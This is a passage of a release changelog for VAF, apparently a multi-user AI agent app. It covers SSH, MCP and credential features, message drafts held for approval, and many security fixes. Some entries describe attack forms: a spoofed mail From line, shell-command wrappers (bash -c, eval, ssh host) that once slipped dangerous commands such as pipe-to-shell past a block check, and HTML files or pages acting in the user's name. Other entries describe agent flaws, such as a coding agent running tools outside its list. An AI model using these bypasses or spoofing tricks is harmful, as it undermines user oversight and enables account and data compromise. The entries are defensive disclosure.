  change without a word. Now the save is refused and a notice offers to reload, keep your
  version as a copy, or overwrite on purpose; your unsaved text stays. If the agent rewrites
  a file you are editing, your draft is kept and the editor tells you, also the words you
  typed while a save was still under way; if it opens another file while you have unsaved
  edits, the editor asks before it replaces them. A Word document that fails to load can no
  longer be saved as an empty file.
- **Excel, PowerPoint and Word files are never saved with less than they had.** The editor
  can only write back what it shows, so saving a workbook with formulas, numbers, pictures or
  formatting, a deck with pictures or layouts, or a document with comments or unsupported
  content used to drop all of that from the original. Such a file now stays untouched: the
  editor tells you what it cannot keep, saves into one copy named "(bearbeitet)", and you
  and the agent go on working in that copy. A Markdown file that contains a table is no
  longer rewritten when you save it from the code view.
- **A mail's sender is read the same way on every supported Python.** Python 3.10 and
  3.11 as installed on Windows and macOS (3.10.11 and 3.11.9, the last installers of those
  series) predate the standard library's stricter address parsing. There, a From line
  such as `me@example.com <stranger@example.org>` counted as mail from the address in the
  display name: a stranger could look like your own mail, which is never answered, or like
  one of your contacts when VAF matched the sender to the contact book. VAF now parses
  every address header the way the patched standard library does, on every version, and
  refuses such a line as unreadable.

## [0.1.0a30] - 2026-09-29

### Added

- **Your agent can work on your servers over SSH.** Tell it "my server is user@host, the
  password is ..." and it can update the server, set it up, or copy a file to or from it. The
  password is stored first and only its name is used, so it appears in no command, no result
  and no log. Each account has its own SSH key, created on first use and protected by a
  passphrase only VAF knows, and its own list of servers; your computer's own SSH setup is
  never used. The first connection to a server always asks you and names the server's
  fingerprint, and a server that later shows a different key is refused. Once the agent has
  put its key on the server, no password is needed any more. Commands run as root through
  `sudo` when asked. The public key and your confirmed servers are in Settings, Connections,
  SSH, and in `vaf ssh key`, `vaf ssh hosts` and `vaf ssh forget`. Every call is confirmed in
  the chat, it does not work over Telegram, WhatsApp or Discord, and regular accounts get it
  only when an admin enables it for them. Not available on Windows yet.

- **Every account can sign in to an MCP server with its own access.** Many hosted MCP
  servers hold your own data, a workspace, a mailbox, a tracker, and want you to sign in
  rather than take one key for the whole installation. An admin now sets such a server to
  "every account signs in on its own" in Settings, Advanced, MCP, and each person signs in
  under Connections, MCP services, in their browser. The agent then uses the service with the
  access of the person it is working for, never with somebody else's; a person who has not
  signed in is told so. Signing out asks the service to invalidate the access. Services that
  do not let VAF register itself take a client the admin registers by hand; the form shows
  the address that client needs.

- **You can just give the agent a password in the chat, and it keeps it safe.** Write
  something like "FTP: user xy, password ..." in the browser, the terminal or on Telegram.
  The agent stores each value in your own encrypted credential store under a name and uses
  it by that name from then on. The value itself is then removed from everywhere VAF keeps
  the chat (the conversation, the saved chat, the chat's notes, the word suggestions, the
  logs), without breaking the conversation, and on Telegram VAF also tries to delete your message
  (possible for 48 hours). What
  cannot be taken back: the provider of the AI model has already received that message, and
  WhatsApp and Discord keep it on their side. For a sensitive password the settings page
  (Connections, "Credentials for commands") is still the way that never shows it to anyone.

- **The agent can run a command in the background and gets told when it is done.** A
  local test server, an upload or a long build used to hold up the agent's whole answer,
  and anything longer than a few minutes was given up on. Now the agent can start such a
  command in the background, keep working, look at its output, type into it (a server
  console) or stop it - which also stops a server the command left running after it
  ended - and when the command ends the chat continues with the result on
  its own - in VAF's own app and terminal app; an application that embeds VAF with a loop
  of its own has to read VAF's task queue to be told. A background command belongs to the
  chat and the person that started it, its output is kept private, at most eight run per
  chat, and they are stopped when VAF is shut down normally (a crash can leave them
  running). They are not available over Telegram, WhatsApp or Discord, where nobody could
  be told when they end.
- **Every account can pair its own Telegram with a code.** On an installation shared by
  several people, only the person who set the bot up could pair a Telegram account, because
  pairing needed the bot token. Now the Telegram card offers **Pair my Telegram** to anyone
  who is not paired yet: it shows a one-time code and a Telegram link, you send the code to
  the bot, and the bot pairs that Telegram account with yours and switches your Telegram on.
  A code works once, for ten minutes, and never takes over a Telegram account another person
  has paired.
- **The agent can ask you a question with answers to pick.** When the agent needs your
  decision in the middle of a task - which variant, which file, go on or stop - it asks with
  the possible answers as buttons under its question, stops there and waits. A click answers,
  or you type your own answer; the picked button stays marked. In the terminal apps and on
  Telegram, WhatsApp and Discord the answers come as a numbered list, and a number or your
  own words answer them. Before, the agent asked in plain text, if at all, and sometimes went
  on and answered its own question.

- **Passwords for your agent's commands stay out of the chat.** Store an FTP login, an API
  token or a database password once under a name in Settings, Connections, "Credentials for
  commands" (or with `vaf secrets set NAME`). The agent uses it by name in the commands it
  runs on your computer, and the value goes only to that command: never to the AI model,
  never into the chat, and it is removed from what the command prints. Before, a password
  typed into the chat went along with every later message.
- **The agent can read a web page for one question, and download files.** Asked something
  specific about a page, the agent now has the page read for that question and gets back only
  the answer, instead of pulling the whole page into the conversation where the part that
  mattered was often cut off. It can also download a file from the web - an archive, a PDF, an
  image - straight into the chat's files, without a shell command.
- **Several reviewers at once.** The agent can now start up to four file or research
  helpers in one go - reviewers of the same work with a different focus each, or separate
  topics - and gets their results together, as one answer, once the last one is done. Before,
  a second helper of the same kind was refused while the first ran. Not in local mode, where
  one model serves everything, and never for the coding helper, which writes into the chat's
  files.
- **`vaf.jail_allows`**: may this account reach this file? The same per-account boundary
  the agent's file tools obey, now askable from outside a tool run, so a route, a preview or
  a save button of your own gives the same answer as the account's tools. See
  docs/EMBEDDING.md.

### Changed

- **The agent can always look at an image when it needs to.** Whenever an AI model that can
  see is set up, the agent has the image tool at hand on every message - to check a
  screenshot or a rendered page in the middle of a task - without a setting. The coding
  helper finds its own screenshots in its project, and the page check names its screenshot
  so every helper can open it.
- **The coding helper no longer tries downloads where it cannot make them.** Its protected
  shell has no internet, and now says so: installs and builds that download go straight to
  the host command, and a download that failed for want of a network is named as such.
- **Long conversations keep more when they are compressed.** When a long chat is shortened
  to fit, the part that is removed is now summarized in proportion to the space available:
  your requests and standing instructions in your own words, the decisions, the files and
  commands, the errors and what is still open. The earlier summary is merged into the new
  one instead of being shrunk to three sentences again, and more of the earlier results are
  kept. Small local models keep the short summary.
- **A chat reads the VAF.md of its own project.** Instructions for a project in a `VAF.md`
  file now reach the chat that works on that project, in the web app and on the messaging
  channels. Before, the web app read the `VAF.md` of the folder VAF was started from, for
  every chat of every person, and a project's own file never counted. In the terminal it
  stays the file of the folder you start `vaf` in.
- **A turn's tools no longer lose their place to the ones that are always offered.** With
  several messengers connected, the tools the agent is offered on every turn filled its tool
  list, and a research question could arrive without the web search. The tools chosen for
  the question now come first.
- **The agent gets the right tools for a follow-up, and no longer tools that only share a
  word with the message.** Before each message VAF picks which tools the agent is offered.
  That choice now reads the last exchanges of the conversation, so "answer him" after a mail
  from Bob offers the mail reply and not WhatsApp. It asks for every tool the task could
  need, the most important first, and keeps that order when the list has to be shortened.
  The fixed word list no longer forces tools in: a message saying "report" used to bring
  the git tools, and "antwort" the mail tools on a WhatsApp reply. The word list now only
  steps in when the choice fails. The tool that stores the agent's plan, which it needs
  before it may send or write anything, is no longer the first one dropped from a long list.
- **The two tools for finding other tools no longer take places from the question's own.**
  The agent is offered up to twelve tools per message (`router_max_tools`), and the two it
  uses to look up any other tool counted among them, so a single weather question already
  filled the list and a larger task lost the tools that sort last. They now come on top of
  the twelve.
- **The agent can look at any image in your files, not only in the chat's workspace.** A
  screenshot or picture saved elsewhere in your files could be read with `read_file` but
  not looked at, so the agent guessed from its file name or bytes. `analyze_image` now takes
  the same files `read_file` may read, for the same person - nothing outside them - and
  `read_file` on an image tells the agent to look at it with `analyze_image` instead of
  returning unreadable bytes.
- **A workflow runs in the background, and the chat carries on when it is done.** A
  workflow the agent started used to hold up its whole answer - and, with one chat worker,
  every other chat - for as long as it ran. Now it runs as a process of its own: the agent
  says it has started, you can keep writing, and when it finishes the result comes back into
  the chat and the agent continues from there. The same checks and the same cleanup run as
  before. A workflow that needs a tool only the chat has (mail, calendar, your own tools)
  still runs in the chat, as before, and so does every workflow when "Sub-Agents: Separate
  Terminals" is switched off.

- **Sender verification is on by default.** VAF reads what your mail provider found out
  about each sender (SPF, DKIM and DMARC) and shows it as a shield next to the mail. Until
  now this stayed off until somebody found a button in the account settings. Gmail and
  Microsoft accounts are now checked right away. Every other account sets itself up once
  enough mail from different senders has arrived. It asks for more evidence than the button
  does, so a few forged mails in a new mailbox cannot set it up wrongly. The button is now
  called **Sender check** and is only needed to set it up again by hand. The phishing and
  outgoing-mail checks also know every mail provider VAF knows now, including web.de and
  T-Online, which were missing.

- **The agent stops at a message it wrote for you, and you can change it before it goes.**
  When the agent writes a mail or a WhatsApp message to somebody else in the chat, its turn now
  ends at the draft instead of carrying on and saying the draft is ready. Click into the text
  (or a mail's subject) to change it; Send sends exactly what you see and lets the agent carry
  on where it stopped, Discard ends it there. The card sits under the answer that wrote it,
  lined up with the tool windows (it used to hang at the bottom of the chat, a little too far
  left), names the person from your contact book and says whether it is a mail or a WhatsApp
  message, and folds a long text. Afterwards it stays as one line saying what became of the
  message, and a new draft to the same person replaces the old one instead of adding a second
  card. The agent is told what you did with each draft. From a terminal: `vaf outbox edit`.

- **The inbox rail is one list of channels, and the views unfold under the one you open.**
  The rail used to carry two groups, "View" on top and "Channels" below, two filters that
  looked unrelated and were easy to leave set against each other. Now there is only the
  channel list: click WhatsApp and it opens to show All, Waiting for an answer, Unread and
  Answered by the agent, each with WhatsApp's own number. "All channels" opens the same way
  and is the one that is open when the inbox opens. On a phone the open channel's views are
  a second strip above the list.

### Fixed

- **The agent reads an open document with its paragraphs apart.** The text of a document open
  in the editor, which the agent gets with your message, ran paragraphs, list items and
  table cells together ("first paragraph.Second paragraph"). They are now separated by line
  breaks and tabs.
- **After connecting a mail account or an MCP service, you land back in VAF even when the
  Web UI runs on another port.** When port 3000 was taken, the Web UI moved to the next free
  port, but the sign-in sent you back to 3000, where nothing answered. It now returns to the
  port the Web UI really runs on (GitHub and cloud drives already used the page's own address,
  and now use the real port in their fallback too).
- **With a local model and a nearly full conversation, the agent can still search for a
  tool.** When the conversation no longer fits and VAF cuts the agent's tools down to a small
  core, that core now includes the tool search, so the agent can still find a tool the core
  leaves out.
- **A sign-in page opens even when getting its address takes a moment.** Connecting a mail
  account, a calendar, a cloud drive or an MCP service first asks VAF for the sign-in address and
  then opens it in a new tab. When that took more than a few seconds, the browser treated the
  new tab as an unrequested popup and silently blocked it, and nothing happened. The tab is now
  opened the moment you click and filled in once the address is there; if the browser blocks it
  anyway, the page is offered as a link.
- **Remote MCP servers work.** VAF could only use MCP servers it starts itself on your
  computer. A server on the internet - the kind most services now offer - never connected:
  VAF did not speak the protocol those servers use, the older SSE variant was not built at
  all, and such a server was skipped when the tools were loaded. Now a remote server is added
  in Settings, Advanced, MCP with its address, over Streamable HTTP or SSE, and its tools
  appear like any other. A server that needs an access token gets one in the same form; it is
  stored encrypted and never shown again.
- **Your MCP server keys are no longer stored in plaintext or shown in the browser.** The
  environment values of an MCP server - typically an API key - sat in plain text in
  `mcp_servers.json`, and the Settings page received them with the server list. They now live
  in VAF's encrypted key ring; the page shows only their names. Existing values move there by
  themselves the next time VAF loads the servers.
- **Two chats using the same MCP tool at once each get their own answer.** Calls to a server
  VAF runs itself could cross: when two came in at the same time, one could receive the
  other's result.
- **Saving an MCP server in Settings keeps its per-tool permissions.** The form rewrote the
  whole entry and dropped the `tool_permissions` you had set in the file.
- **No more nameless 06:00 automation that cannot be deleted.** An automation's run history
  was read as if it were an automation of its own: it showed up in the list without a name, set
  to daily at 06:00, deleting it did nothing, it came back after every restart, and it would have
  run an empty task every morning. Every automation that has run would have gained such a twin.
  Run histories are no longer read as automations, and the phantom is gone.

- **The agent no longer loops on "no plan" or calls its own plan hint an attack.** On tasks
  with several steps, the agent was told "PLAN LOADED: NO, SYSTEM LOCKED" for the rest of its
  answer even after it had set a plan, so it set the plan again and again, and some answers
  warned you about an "injected instruction". The hint is now checked at every step and says
  only what really applies: tools that change something wait until a plan is set. A plan that
  is only a placeholder like "test" no longer counts as one.

- **Timed automations run again.** Once your account had a timezone set, the automation
  scheduler failed to start ("No module named 'pytz'" in the log), so no daily, weekly,
  monthly, hourly or one-time automation ran. The scheduler now fires each automation at the
  next run the automations list and the calendar show, computed in your timezone with
  Python's own time zone support, and no longer needs the `schedule` package at all. A
  monthly automation on the 31st now runs in the next month that has a 31st instead of
  showing no next run.

- **In a long task the agent no longer forgets what you asked for.** When a task took many
  steps, VAF shortened the conversation along the way and eventually dropped your request
  itself. The agent then went by a note that was meant to hold your current request but
  still held the one before it, and in a live test it went back to the previous task and
  called the actual task an accident. That chat was also saved without the steps it took.
  Your request is now always kept, the note always holds the message being answered (and
  only what you wrote yourself, never an automatic "command finished" message), and the
  steps are saved.

- **`vaf run prompt` works, and `vaf prompt "..."` works without `-p`.** `vaf run prompt -p
  "..."` failed with "No such option: -p", and `vaf prompt "Hello"`, the way the README shows it,
  asked for `-p`. Both commands are now one and take the prompt either way. `vaf prompt` also
  runs as you now, like the rest of the terminal app, so it shares your memory with the app
  instead of keeping its own.

- **The agent's to-do list accepts plain lines.** When the agent wrote its steps as simple
  lines instead of the expected entries, the whole update was refused and the agent had to try
  again. VAF now turns such lines into steps.

- **The agent gets the tools your request needs, not coding and git tools it read into a
  hint.** When VAF suggested a workflow for a message, it picked the agent's tools from that
  suggestion as well as from your words, and a word inside the suggestion made it add the
  coding agent and two git tools to requests that had nothing to do with code. They took up
  room, and a shell command the task needed could drop out. VAF now picks the tools from what
  you wrote, and still offers the tool a suggestion names.

- **After you send a draft, the agent can confirm it went out.** When you pressed Send on
  a draft in the chat, the agent was told the message was sent, said so, and was then
  made to take it back ("I cannot confirm this"), because the check on its answers only
  counted tool results. What VAF itself reports now counts. The agent can also look up
  what became of its drafts (sent, discarded, replaced or still waiting), so it no longer
  reports a mail you sent the day before as still waiting.
- **The agent finds your sent mail whatever your mailbox calls the folder.** It looked for
  "[Gmail]/Sent Mail" in a German Gmail, where the folder is called "Gesendet", found
  nothing, and concluded the mail was never sent. Folders can now be asked for by what
  they are (sent, drafts, trash, spam, archive), and a folder that does not exist is
  answered with the folders that do, instead of "no mail found".
- **A tool call with broken arguments is no longer run without them.** When the model
  sent a call with malformed arguments, the tool ran with none and could report success
  for work it never did: a plan the agent meant to save was silently lost, and its next
  answer went back to an earlier task. Such a call is now refused and the model sends it
  again.
- **The agent no longer mistakes its own chat for another one.** Your previous message in
  the same chat reached the agent labelled "previous chat", which made it treat its own
  request as someone else's.
- **"Only this time" works for running Python on your computer.** Allowing the agent to run
  Python code on your computer once was offered by the dialog and then refused by the tool
  itself, so only "for this chat" or "always" worked. Now "only this time" runs that one piece
  of code and remembers nothing.
- **The agent sees mail from other Gmail users again.** With a Gmail address (or one at
  web.de, GMX and other free-mail providers), VAF treated the provider's whole domain as
  yours, so every mail from another Gmail user looked like somebody pretending to be you.
  The phishing filter hid those mails from the agent, and your own sent mail could put a
  false "somebody writes as you" warning into the security log. Only your own addresses
  count as yours now, and a mail that really forges them is still caught.

- **Long host commands are no longer cut off after two minutes.** A shell command on the
  machine could be given up to five minutes, but VAF stopped waiting for it after two and
  reported a timeout while the build was still running. It now waits as long as the command
  was allowed to run, now up to ten minutes. Tools that come from a plugin or an embedding
  application can say the same for themselves.
- **Long tool output keeps its end.** When a tool's output was too long, only its beginning
  reached the agent, so a failing build looked like a clean one: the error and the exit code
  are printed last. The agent now sees the beginning and the end, with a note of how much
  was left out in between.
- **A user account without admin rights can no longer take over your Telegram or Discord bot.**
  On an installation shared by several people, a non-admin could save their own version of
  a messenger connection, including its whitelist and its bot token, as long as they left
  out the on/off switch. That could make them the bot's owner. Their on/off switch also
  stopped or started the bot for everybody. Only an admin can change a messenger connection
  or start and stop its bot now. On Telegram, everyone else's switch and their Disconnect
  button turn it on or off for themselves only; Discord stays the admin's own connection,
  which other accounts do not see at all.
- **Another account can no longer take over your Telegram chat.** Any signed-in account
  could send your Telegram id to the pairing step and become the owner of your chat with the
  bot: its agent answered you, and it could read the conversation. Setting the bot up is now
  for admins only, everyone else pairs their own Telegram with a code (see Added), one
  account can no longer take over another's relay contact, and the Telegram card tells an
  account whether its own Telegram is paired instead of pointing it at a setup it cannot do.
- **Turning Telegram off for your account now turns it off.** The switch on the Telegram
  card was saved and shown, but the bot kept answering you and VAF kept writing to you
  there. Now the bot answers you, your relay contacts and your contacts only while your
  switch is on, and nothing reaches you there while it is off. Admins' Telegram follows the
  bot's own switch, as before.
- **Another account's agent can no longer message or read your Discord.** The Discord bot
  belongs to the machine's admin, but another account's agent could send its messages to the
  admin's Discord and read the admin's Discord conversation. Discord is now reached and read
  from the admin's own account only, and the Discord card is shown to admins only.
- **A second admin account counts as an admin in the Telegram and WhatsApp settings too.**
  Those windows showed a second admin only their own entries and a Telegram switch that
  nothing could turn on, while the rest of VAF treated them as an admin. And a second
  admin's WhatsApp switch was the main admin's: turning it off turned the main admin's
  WhatsApp off, and the second admin's own never started. It is their own switch now.
- **Your Telegram and Discord bot tokens are no longer stored in plaintext or shown to the
  browser.** They sat in `config.json` in plain text, and the settings page received them
  with the rest of the connection settings - the setup wizard even filled the token in again.
  They now live in VAF's encrypted key ring beside its other secrets, and the browser never
  receives them: reopening the wizard shows that a token is stored instead of the token.
  Existing installations move over by themselves the first time the token is used, with
  nothing to re-enter. Pasting a token into `config.json` by hand still works; it is moved
  the same way. If you ever go back to an older VAF version, enter the bot token once more
  (a token can always be taken from BotFather or the Discord developer portal again).
- **Disconnecting Discord now actually disconnects it.** The button looked like it worked,
  but the bot token and the whole Discord configuration stayed on disk. Disconnecting
  Telegram or Discord now stops the bot and removes its token and settings in one step.
- **Your WhatsApp login files are private to your user account.** The files that make up a
  linked WhatsApp session were readable by every other account on the same computer. They
  are now owner-only (Linux and macOS), including the ones written before this update.
- **Your main messenger can only be one VAF can deliver to.** Settings offered Slack, Signal
  and Mail as the channel for proactive messages. None of them can deliver today: Signal and
  Mail were thrown away when saved, and Slack was kept while every message meant for it
  quietly went to the web UI instead. The choice is now WhatsApp, Telegram or Discord, the
  channels with a working connection, and Slack joins them once it has one. If you had
  picked Slack, the agent asks once which messenger to use.
- **Every messaging channel VAF learns later starts locked down.** VAF keeps tools such as
  the host shell, Python, the browser agent, timers and the tool and workflow builders away
  from chats. Four of them were locked on WhatsApp, Telegram and Discord by name, which
  would have left them open on the next channel added. They now lock every chat channel,
  including ones that do not exist yet, and the list of channels lives in one place instead
  of about forty-five.
- **The inbox, the mail window and the messenger windows follow your theme again.** Light mode
  is the default, and six windows ignored it: the inbox, the mail client with its account
  panel, and the WhatsApp, Telegram and Discord windows. Every colour in them was written out
  by hand, which gives a window exactly one appearance, and the one they were written in was
  dark. So with light mode on you opened the inbox and got a near-black panel sitting in a
  white app, with grey-on-grey text in it. They now take their surfaces, their text, their
  chips and their buttons from the same palette as the rest of VAF, so both themes are right
  and the windows read as one family again. Dark mode keeps the appearance it always had. The
  two things a window can get wrong here, a dark surface or a pale text colour that only one
  theme can render, are now caught by a test instead of by somebody opening the window.

### Security

- **On a shared installation, an account opens and saves only its own files.** The web app's
  file routes, which open a file in the viewer or the editor and save it back, served your
  Documents, your Downloads and VAF's data folder to every signed-in account, and the save
  routes checked nobody at all: another account could overwrite files anywhere in those
  folders, including a folder VAF loads tools from. Now an account without admin rights opens
  and saves exactly where its own agent may work - its own project folder, the shared folders
  of its rooms, and the skills it can see - and an admin keeps what it had. A refused file no
  longer tells whether it exists. The internal routes through which VAF's helper processes
  report progress are for those local processes only. The editor's draft of a text you asked
  for now lives in the chat's own files instead of VAF's data folder. The desktop window's
  save dialog refuses when it cannot check where a file lies.

- **An HTML file you open in VAF can no longer act as you.** The HTML viewer showed a file's
  page with its scripts running as part of the app, so a downloaded page, a file from a shared
  room or one the agent wrote could read your login and use VAF in your name. The document
  editor let such a file run code the same way through an image error or an embedded frame,
  and so did printing or exporting it as PDF, on the desktop too. A research report's text,
  which the agent writes from web pages, went into the app unfiltered, and its print ran
  unprotected. Pages in the HTML viewer still run their scripts (charts keep working), but
  walled off from the app; the editor and the prints run no code from the file at all; research
  text is cleaned where the agent writes it, and again before it is shown or printed; the saved
  report file no longer carries markup from its title or source links either.

- **Files, sign-in pages and images from outside are delivered as data, not as pages.** An
  old download address served an HTML or SVG file straight into the browser as part of VAF,
  and checked no owner; it had no remaining use and is gone. Two routes that turn Office files
  into something the editor can show checked only the folders, so on a shared installation
  one account could read another's project documents through them; they now check the owner
  like the file route does. After a GitHub or cloud sign-in, VAF followed any return address a
  sign-in was started with, and the error page put it into a link unescaped; only VAF's own
  address is accepted now. Remote mail images, mail attachments and WhatsApp profile pictures
  are only passed on as real picture formats; a sender could get HTML through by naming two
  types at once.

- **Another web page can no longer use VAF as you.** VAF treats a request from your own
  computer as coming from you, so the app works without logging in, and it allowed web pages
  from any local or home-network address to read its answers. A web page from such an address,
  open in a browser on the VAF computer, could therefore read your data and send requests in
  your name. A page from elsewhere could still send requests, and a page on another local port
  could open the app's live connection with your login. VAF now checks where the browser says a
  request comes from, and refuses anything from a page that is not VAF's own. This covers every
  mode, including the default one without network access, and also the live connection. The app,
  other devices through VAF's HTTPS address, and the command line work as before. If you run
  VAF behind your own Nginx, update the forwarding headers from the Nginx guide: a host name
  must now be passed as `X-Forwarded-Host`, and the guide's old example also let a device on the
  network pass itself off as the VAF computer.

- **A dangerous command wrapped in another command is refused like the command itself.** A few
  catastrophic commands are refused on your computer even after you confirm them, such as
  deleting the whole disk or piping a download straight into a shell. The check only looked at
  the outer command. Wrapped in `bash -c '...'`, `su -c`, `eval`, `sudo -u root`,
  `nice -n 10`, `timeout 5` or `ssh host '...'`, or placed inside `"$(...)"`, all ten tested
  forms went through. The check now looks inside, and it refuses a command nested too deeply to
  follow. A command sent to another machine over ssh is checked by the same core rules, with
  one difference: an installer piped into a shell is shown in the confirmation there instead of
  refused, because that is how software such as Docker is commonly installed on a server.

- **Host Python no longer runs from a messaging channel.** With the admin setting that gives
  Telegram, WhatsApp and Discord the same tools as the app switched on (the default), the
  agent's tool that runs Python directly on your computer worked from a chat message without
  any confirmation, as soon as it had been set to "always allow" once. The host shell was
  protected against this, the Python tool was not. Both are now refused on every messaging
  channel, because a confirmation cannot be shown there. In the app nothing changes.

- **Only an admin can change the MCP settings.** Any account could switch off the MCP tools for
  everybody, change how long VAF waits for MCP servers at startup, and set the address a
  sign-in to an MCP server sends its authorization code to. All MCP settings are now admin-only,
  like the other settings that apply to the whole installation.
- **Word suggestions in the chat come only from your own words.** The suggestions shown while
  you type were learned from every message of every account on the installation, kept in one
  file other accounts on the computer could read, and offered to everyone. So a word one person
  had typed, a name or a password, could be suggested to another. Each account now has its own
  suggestions, stored encrypted and readable only by you. What the machine owner's suggestions
  had learned before stays the owner's.

- **Your login no longer ends up in the tray log.** The app's connection carries your login
  token, and a filter is meant to hide it in the log. With network access switched on, the
  built-in HTTPS proxy started its server without that filter, which switched it off for the
  whole app whenever the proxy happened to start last: the full token was then written to
  `tray_debug.log`, a file other accounts on the computer can read. Every server now keeps the
  filter.

- **"Allow once" means once, and there is a new "For this chat".** Answering "Allow once" to
  a tool confirmation used to leave that tool allowed for the rest of the server process: in
  every chat, for every account on the machine, and without any trace. Now "Only this time"
  runs that one call and nothing else, and the dialog has a fourth answer, **For this chat**,
  which keeps the tool allowed for you in that chat only, until VAF restarts. The terminal
  prompt and the terminal app offer the same four answers, and the dialog is now translated.
- **The coding agent runs only the tools it was given.** It would run any tool whose name
  the model came up with, including administrator-only ones, and a continued coding run
  started without knowing whose account it worked for. It now refuses tools outside its own
  list, keeps the administrator-only rules, and always runs as the account that started it.
  It still uses the host shell without asking, for accounts that are allowed to use it, so a
  local build does not stop for a question.
- **Unsandboxed Python after a blocked sandbox run asks in the app and runs as you.** The
  offer to run the code with `python_exec` asked only in a terminal and then ran with the
  owner's settings, even for another account. It now uses the same dialog as every other
  tool, and "For this chat" works for it too.
- **Passwords stay hidden in the confirmation dialog.** Passwords passed as `curl -u`,
  `--user`, `lftp -u`, `sshpass -p`, `mysql -p`, a Basic or API-key header, an assignment such
  as `FTP_PASS=...` or a quoted `--password="..."` were shown in full; the quoted form even
  showed the password while claiming it was hidden. The web dialog also never showed the note
  that something had been hidden. All of these are fixed.
- **Web pages are no longer fetched without a certificate check.** When a site's certificate
  could not be verified, page fetching quietly tried again without checking it and kept the
  result. It now reports the certificate error instead.

## [0.1.0a29] - 2026-09-20

### Added

- **A message your agent writes for you waits for your word.** Ask for a mail in the chat and
  it is no longer gone the moment the agent has written it: it is prepared in full and parked
  as a draft, and a card under the answer sends or discards it. The same holds for a WhatsApp
  message the agent addresses to a number, the one messenger message that can reach somebody
  other than you. Telegram and Discord messages are untouched, because they can only reach
  your own devices. Nothing changes for automations, workflows, Front Office answers, a
  reminder you scheduled or anything else that runs while you are not there: those still send,
  because nobody is waiting at the screen to agree. `vaf outbox list`, `vaf outbox send` and
  `vaf outbox discard` do the same from a terminal, and `outward_send_hold` turns the whole
  thing off. The
  card belongs to the chat you asked in: switch chats while the agent is still writing and the
  draft stays where it was, with the red dot on that chat in the list until you go back. Send
  waits three seconds before it can be pressed, and the card glows softly while it does, so the
  message gets read before it goes; discarding it is possible at once. A draft is only ever
  used up by a send that reports the message left: if the WhatsApp bridge is down or the mail
  cannot go out, the draft stays in the card with the reason on it, and it is yours to try
  again or drop. If VAF is killed in the middle of a send, the draft comes back saying the
  message may already have been on its way, and that one can only be dropped: nothing here
  may hand you a button that sends the same message twice. The same holds for a mail: a send
  that did not leave keeps the draft in the card with the reason (it used to vanish into the
  mail outbox's failed list with nothing said, and so did one sent from the mail window), and
  one handed to the server without an answer comes back without a Send button. The card, the
  terminal and the mail window show every address a mail goes to, Cc and Bcc included, and the
  names of the files that leave with it, because what you approve is what leaves.
- **Inbound on Discord.** The Inbound window switches Discord like the other channels:
  with it on, anybody the admin has not decided about is answered in Front Office mode when
  they write the bot a direct message, and added to the admin's book (where they can be
  blocked for good); the paired admin's DM stays the full agent and guild channels are never
  answered. The Discord window badges such a chat as Contact, and the inbox's mode says
  `contact` for it and `readonly` for a kept stranger's DM instead of `admin` for every row.
  The admission a bridge makes (the record, what you decided about that person, the policy's
  answer and the enrolment with its event) is one shared function now, used by Discord and by
  Telegram's stranger path. What the agent learns in such a chat lands in that chat's own
  memory namespace, as it does for a WhatsApp or Telegram contact, never in the admin's general
  memory.
- **The contact is the hub, not the channel.** While answering a contact, the agent has one
  read tool, `contact_history`: what that person wrote to you before and what went to them,
  across WhatsApp, Telegram, Discord and mail, newest first, with a channel filter and a
  search word. So Bob asking on WhatsApp "did you get my mail about the offer?" is answered
  from Bob's own mail, and "as we said on WhatsApp" in a mail from Bob's chat. The tool
  takes no name and no id: the person it reads is the one the turn is answering, pinned by
  the runner, and your notes about them, other people and your other conversations stay
  out of reach.
- **Inbound answers mail, draft first.** The Inbound window's E-Mail row has a switch like
  WhatsApp and Telegram, plus a reply mode: draft first (the default) or send at once. With
  it on, a mail from a sender your mail provider verified gets an answer written in Front
  Office mode, as a complete mail; in draft mode the answer waits in the mail outbox and
  shows up in the inbox and above the thread in the mail window ("Your agent's draft"), with
  Send, Edit and Discard. Nothing else is answered: bounces, read receipts, out-of-office
  replies, mailing lists, bulk mail, our own mail coming back, and every sender the provider
  did not verify are left to you, and mail from before the switch was turned on is never
  touched. Every answered conversation is a case: the agent's mail carries a signed case
  anchor as its Message-ID, so a reply is recognised with certainty and only from somebody
  already on that case; a reply into a case the agent wrote in gets through even with the
  channel switched off, and that is the one door of its kind left anywhere. At most three
  automatic answers per address and hour, ten per day. A new sender the agent answers is added
  to the contact book without a decision on them, where you can allow or block them. Three new
  security log entries: a mail claiming your own domain that did not authenticate, a case
  anchor that is not yours, and an address that reached the cap.
- **The mail client says who really wrote a mail.** Every message now gets a verdict
  when it is synced: whether a person wrote it (a bounce, a read receipt, an
  out-of-office reply, a mailing list, bulk mail and a calendar invitation are
  recognised from the headers, not guessed from the text) and whether the sender is who
  the From line claims, read from the authentication results your own mail provider
  writes into the mail (SPF, DKIM, DMARC, with the alignment rule DMARC uses). The mail
  window shows it as a shield on every thread row and in the reader: green for a
  verified sender, grey for a pass on another domain, a warning for an unverified one,
  red when a mail claims your own domain; machine mail shows its kind. The account
  panel learns your provider's id from the mailbox with one click and re-assesses the
  stored mail; until then the badge stays quiet rather than crying wolf. The inbox keeps
  machine mail off "Waits for you", and the agent's phishing filter now counts a failed
  authentication and a spoofed own domain, and grants a trusted sender domain its
  bypass only when the mail really came from it.
- **Inbound has a home in Settings.** Under Connections, right below Contacts, an "Inbound"
  card opens the window for the agent's answers to incoming requests (the Front Office).
  On the right, a switch per channel: switching WhatsApp or Telegram on means everybody you
  have not decided about is answered there in Front Office mode, and a new sender is added to
  your book when they write. The switch grants nobody, and it refuses nobody: a contact you
  allowed is answered even with the switch off, and a contact you blocked is answered nowhere,
  switch on or not (switching on asks once; every change is a
  `front_office_changed` entry in the security log). On the left, your instructions for those
  answers (who the agent speaks for, the tone, what it may promise, what it must never say) and the
  knowledge: PDF, TXT or MD documents learned into a lane of the memory store that only a
  contact's answer reads. The inbox's rail has an "Inbound" entry that opens the window,
  and the window's header an "Open inbox" for the way back. Until now the agent answered
  only contacts with the flag, and only after the door had been opened by hand in
  `config.json` (`channel_ingress_policy`), while the contact book said the agent answers
  them; the hint under each person now says what their own state means.

### Changed

- **The update button now sits with the update it applies.** In the Update and Repair
  dialog the "Update now" button was pinned to the foot of the version column, a full
  screen below the card that announces the new version, its release notes and the
  restart warning; on a laptop the empty space between the two was taller than the
  card itself. The button, and the confirmation step it opens, now sit inside that card
  directly under the warning, and only "Check for updates" stays at the foot, where it
  is the action for the case that there is no update card at all. The card also prints
  the exact version of the update (for example 0.1.0a28) under the short one, the way
  the installed-version card already does: during a prerelease series every version
  reads "v0.1" otherwise, so the line did not say which update it was offering.

### Security

